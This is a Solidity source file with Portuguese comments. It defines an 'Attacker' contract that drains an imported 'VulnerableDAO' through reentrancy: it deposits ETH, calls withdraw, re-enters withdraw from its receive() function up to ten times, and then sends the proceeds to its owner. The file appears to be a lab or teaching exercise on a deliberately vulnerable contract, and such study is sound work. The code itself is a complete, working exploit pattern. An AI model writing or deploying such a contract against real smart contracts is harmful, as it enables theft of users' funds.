// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// Importa o contrato vulnerável (assumindo que estão na mesma pasta 'src')
import "./Dao_atualizado.sol";

contract Attacker {
    VulnerableDAO public dao;
    address public owner;
    uint256 public attackCount;

    constructor(address _dao) {
        dao = VulnerableDAO(_dao);
        owner = msg.sender;
    }

    // Inicia o ataque
    function attack() external payable {
        require(msg.value >= 1 ether, "Envie pelo menos 1 ETH para iniciar");
        
        // 1. Deposita para ter saldo inicial e direito de saque
        dao.deposit{value: msg.value}();
        
        // 2. Chama o saque, iniciando a armadilha
        dao.withdraw();
    }

    // Função que recebe o Ether e reentra na DAO
    receive() external payable {
        // Se a DAO ainda tiver dinheiro e não tivermos excedido o limite de segurança (gas)
        if (address(dao).balance >= 1 ether && attackCount < 10) {
            attackCount++;
            // A REENTRÂNCIA ACONTECE AQUI
            dao.withdraw();
        }
    }

    // Função para o hacker pegar o dinheiro roubado do contrato
    function withdrawAll() external {
        require(msg.sender == owner, "Apenas dono");
        payable(owner).transfer(address(this).balance);
    }
}